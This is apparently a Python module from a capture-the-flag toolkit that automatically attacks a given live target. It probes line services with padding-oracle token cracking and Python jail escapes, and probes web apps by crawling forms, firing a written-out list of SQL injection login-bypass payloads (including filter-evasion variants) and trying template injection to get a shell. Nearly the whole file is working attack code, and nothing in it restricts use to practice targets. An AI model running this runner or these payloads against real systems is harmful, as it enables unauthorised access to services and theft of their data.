"""Standard attacks run against a live target, beside the models and without using any model quota.

Reads --target (and --desc for hints), decides which well-understood bug classes are worth trying, and
runs the tested attacks in ctfkit against the real service. Prints one JSON object per finding, like
ctfquick: {"how": short label, "text": what came back, "sure": true only for a flag the service gave up}.

It never brute-forces and never touches anything but the one target it is given. A polite, bounded probe.

    python -m ctfkit.auto --target 'nc host 1337' --desc desc.txt
    python -m ctfkit.auto --target http://host:8000/
"""
import argparse
import json
import re
import sys
import urllib.parse
import urllib.request

from . import crypto
from .jail import Stuck, pyjail
from .net import Conn
from .ssti import Stuck as SStuck
from .ssti import ssti, template_signs

FLAG = re.compile(r"[A-Za-z][A-Za-z0-9_]{1,24}\{[^{}\s]{2,200}\}")


def say(how, text, sure=False):
    print(json.dumps({"how": how, "text": str(text)[:4000], "sure": bool(sure)}), flush=True)


def has_flag(text):
    m = FLAG.search(text or "")
    return m.group(0) if m else ""


# ------------------------------------------------------------------ line services (nc)
JAIL_WORDS = re.compile(r"(?i)\b(jail|sandbox|escape|eval|exec|pyjail|calc|calculator|expression|repl|input\(\)|"
                        r"restricted|builtins|filter|forbidden|banned|blacklist)\b|>>>|\bpy>|calc>")
TOKEN_WORDS = re.compile(r"(?i)\b(token|session|cookie|cipher|encrypted|padding|cbc|decrypt|oracle|welcome back)\b")


def line_service(target, desc, timeout):
    """A service that speaks in lines: tell a Python jail from a token/padding oracle and run the right attack."""
    try:
        io = Conn(target, timeout=timeout)
    except OSError as e:
        say("connect", f"could not connect to {target}: {e}")
        return
    banner = io.banner or ""
    hint = banner + "\n" + desc
    hex_tok = re.search(r"\b([0-9a-fA-F]{32,})\b", banner)
    b64_tok = re.search(r"\b([A-Za-z0-9+/]{40,}={0,2})\b", banner)

    # A token handed out with a prompt, and the description talks of sessions/ciphers: try a padding oracle.
    token = hex_tok.group(1) if hex_tok else (b64_tok.group(1) if b64_tok else "")
    if token and (TOKEN_WORDS.search(hint) or io.prompts):
        try:
            plain = crypto.crack_token(io.ask_all, token, show=lambda *_: None)
            if plain:
                f = has_flag(plain.decode("latin-1"))
                say("padding oracle on the session token", plain.decode("latin-1"), sure=bool(f))
                return
        except Exception as e:
            say("padding-oracle attempt", f"did not break the token: {type(e).__name__}: {str(e)[:150]}")

    # Looks like a Python jail: let pyjail learn the filter and escape.
    if JAIL_WORDS.search(hint) or _smells_like_eval(io):
        try:
            j = pyjail(io.ask, show=lambda *_: None)
            got = j.solve()
            f = has_flag(got)
            if got.strip():
                say(f"python jail escape ({j.payload[:60]}...)" if j.payload else "python jail escape", got, sure=bool(f))
                return
        except Stuck as e:
            say("jail-escape attempt", f"no escape passed the filter: {str(e)[:150]}")
        except Exception as e:
            say("jail-escape attempt", f"{type(e).__name__}: {str(e)[:150]}")


def _smells_like_eval(io):
    """Does the service evaluate what we send? Ask it something only an evaluator answers, carefully."""
    try:
        a = io.ask("7*191")
        b = io.ask("7+191")
        return a and b and "1337" in a and "198" in b
    except OSError:
        return False


# ------------------------------------------------------------------ web targets
def fetch(url, data=None, timeout=10, session=None):
    if session is not None:
        r = session.post(url, data=data, timeout=timeout) if data else session.get(url, timeout=timeout)
        return r.text, r.url
    body = urllib.parse.urlencode(data).encode() if data else None
    req = urllib.request.Request(url, data=body, headers={"User-Agent": "ctfkit"})
    with urllib.request.urlopen(req, timeout=timeout) as fh:
        return fh.read(400000).decode("latin-1"), fh.geturl()


def forms_in(html, base):
    """[(action_url, method, [field names])] for every form on the page."""
    out = []
    for f in re.finditer(r"(?is)<form\b([^>]*)>(.*?)</form>", html):
        attrs, body = f.group(1), f.group(2)
        action = (re.search(r"""action\s*=\s*['"]?([^'">\s]*)""", attrs) or [None, ""])[1]
        method = (re.search(r"""method\s*=\s*['"]?(\w+)""", attrs) or [None, "get"])[1].lower()
        fields = re.findall(r"""(?is)<(?:input|textarea|select)\b[^>]*\bname\s*=\s*['"]?([^'">\s]+)""", body)
        out.append((urllib.parse.urljoin(base, action) if action else base, method, fields))
    return out


SQL_BYPASS = ["admin'-- -", "admin'#", "' or '1'='1'-- -", "' or 1=1-- -", "' or 1=1#", "') or ('1'='1'-- -",
              "admin'/**/or/**/'1'='1'-- -",
              # a not-equal tautology needs no keyword, and an open /* comments out the password check:
              # this beats the common filter that strips spaces and or/and and quotes in the password.
              "x'<>'1'/*", "'<>'1'/*", "x'<>'y'/*", "admin'/*", "'oorr'1'='1'/*", "x'oorr'1'oorr'1'='1",
              "' oorr 1=1-- -", "admin'||'1'='1", "' or 1=1 limit 1-- -", "'='"]


def links_in(html, base, origin):
    """Same-origin page links worth following one step, closest-looking first."""
    out = []
    for href in re.findall(r"""(?is)<a\b[^>]*\bhref\s*=\s*['"]?([^'">\s]+)""", html):
        u = urllib.parse.urljoin(base, href.split("#")[0])
        if u.startswith(origin) and u not in out and not re.search(r"(?i)logout|\.(png|jpg|css|js|ico|svg)$", u):
            out.append(u)
    return out[:8]


def _crawl(start, start_html, origin, timeout, session, pages, budget):
    """Follow same-origin links one step from a page, filling pages{url: html}, up to budget fetches."""
    for u in links_in(start_html, start, origin):
        if len(pages) >= budget:
            break
        if u not in pages:
            try:
                pages[u] = fetch(u, timeout=timeout, session=session)[0]
            except Exception:
                pages[u] = ""


def web(target, desc, timeout):
    try:
        import requests
        session = requests.Session()
    except Exception:
        session = None
    try:
        page, url = fetch(target, timeout=timeout, session=session)
    except Exception as e:
        say("fetch", f"could not fetch {target}: {type(e).__name__}: {e}")
        return
    q = urllib.parse.urlparse(url)
    origin = f"{q.scheme}://{q.netloc}"
    pages = {url: page}                                  # url -> html, grown as crawling and login open pages up
    # The form that matters (login, or the injectable one) is often one link away: crawl before touching anything.
    _crawl(url, page, origin, timeout, session, pages, budget=10)

    # Beat a login first: a session cookie usually unlocks the pages where the real bug lives.
    for src, html in list(pages.items()):
        done = False
        for action, method, fields in forms_in(html, src):
            text_fields = [f for f in fields if f]
            looks_login = re.search(r"(?i)pass|pwd|\bpw\b|login|user|email|account|secret", " ".join(fields)) or \
                (len(text_fields) == 2 and re.search(r"(?i)name|user|id", " ".join(fields)))
            if not (text_fields and looks_login):
                continue
            after, after_url = _sql_login(action, method, fields, timeout, session)
            if after:
                pages[after_url] = after                     # the post-redirect page, so form actions resolve right
                _crawl(after_url, after, origin, timeout, session, pages, budget=16)
                done = True
                break
        if done:
            break

    points = []                                          # (label, send-one-payload function)
    # Query parameters already in the target URL are injection points.
    tq = urllib.parse.urlparse(target)
    for key in urllib.parse.parse_qs(tq.query):
        def send(p, key=key, tq=tq):
            parts = dict(urllib.parse.parse_qsl(tq.query)); parts[key] = p
            return fetch(tq._replace(query=urllib.parse.urlencode(parts)).geturl(), timeout=timeout, session=session)[0]
        points.append((f"query parameter {key}", send))
    # Every text field of every form we can now see.
    seen = set()
    for src, html in pages.items():
        for action, method, fields in forms_in(html, src):
            for field in [f for f in fields if f]:
                if (action, field) in seen or re.search(r"(?i)pass|pwd|csrf|token", field):
                    continue
                seen.add((action, field))

                def send(p, action=action, method=method, fields=fields, field=field):
                    data = {f: ("admin" if f != field else p) for f in fields}
                    if method == "get":
                        return fetch(action + ("&" if "?" in action else "?") + urllib.parse.urlencode(data), timeout=timeout, session=session)[0]
                    return fetch(action, data=data, timeout=timeout, session=session)[0]
                points.append((f"form field {field} -> {action}", send))

    for label, send in points:
        _try_ssti(label, send)


def _sql_login(action, method, fields, timeout, session):
    """Walk a short ladder of classic login bypasses; return (page, url) a working one opens, ("","") if none."""
    userf = next((f for f in fields if re.search(r"(?i)user|name|email|login", f)), fields[0])
    passf = next((f for f in fields if re.search(r"(?i)pass|pwd", f)), fields[-1])

    def post(creds):
        data = {f: "x" for f in fields}
        data.update(creds)
        if method == "post":
            return fetch(action, data=data, timeout=timeout, session=session)
        return fetch(action + "?" + urllib.parse.urlencode(data), timeout=timeout, session=session)
    try:
        base = post({userf: "nope_zzz", passf: "nope_zzz"})[0]
    except Exception:
        base = ""
    for payload in SQL_BYPASS:
        try:
            got, got_url = post({userf: payload, passf: payload})
        except Exception:
            continue
        f = has_flag(got)
        if f:
            say(f"SQL login bypass ({payload})", got, sure=True)
            return got, got_url
        if base and _changed(base, got):
            say(f"SQL login bypass ({payload}) changed the response", got[:800])
            return got, got_url
    return "", ""


def _changed(a, b):
    """A login response that is clearly not the failed-login page any more."""
    if abs(len(a) - len(b)) > max(120, 0.3 * len(a)):
        return True
    bad = re.search(r"(?i)invalid|incorrect|wrong|try again|denied|failed", a)
    return bool(bad) and not re.search(r"(?i)invalid|incorrect|wrong|try again|denied|failed", b)


def _try_ssti(label, send):
    # First the cheap check: does any template expression get worked out here at all?
    try:
        if "1337" not in str(send("zq7*191qz")) and not template_signs(lambda p: send(p)):
            return
    except Exception:
        return
    try:
        t = ssti(lambda p: send(p), show=lambda *_: None)
        got = t.solve()
        f = has_flag(got)
        say(f"template injection via {label} ({t.engine})", got or t.payload, sure=bool(f))
    except SStuck:
        say(f"template injection via {label}", "an expression is evaluated but no payload got a shell")
    except Exception as e:
        say(f"template-injection attempt via {label}", f"{type(e).__name__}: {str(e)[:150]}")


# ------------------------------------------------------------------ entry
def run(target, desc="", timeout=10):
    target = target.strip()
    if re.match(r"(?i)https?://", target):
        web(target, desc, timeout)
    elif re.search(r"\bnc\s+\S+\s+\d+|^[\w.-]+:\d{2,5}$|^(ssl|tls|tcp)://|s_client", target):
        line_service(target, desc, timeout)
    else:
        say("target", f"not a kind of target this runner handles: {target[:80]}")


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--desc", default="")
    ap.add_argument("--timeout", type=float, default=10)
    a = ap.parse_args(argv)
    desc = ""
    if a.desc:
        try:
            with open(a.desc, encoding="utf-8", errors="replace") as fh:
                desc = fh.read(20000)
        except OSError:
            desc = a.desc
    try:
        run(a.target, desc, a.timeout)
    except Exception as e:
        say("auto", f"stopped: {type(e).__name__}: {str(e)[:200]}")


if __name__ == "__main__":
    main()
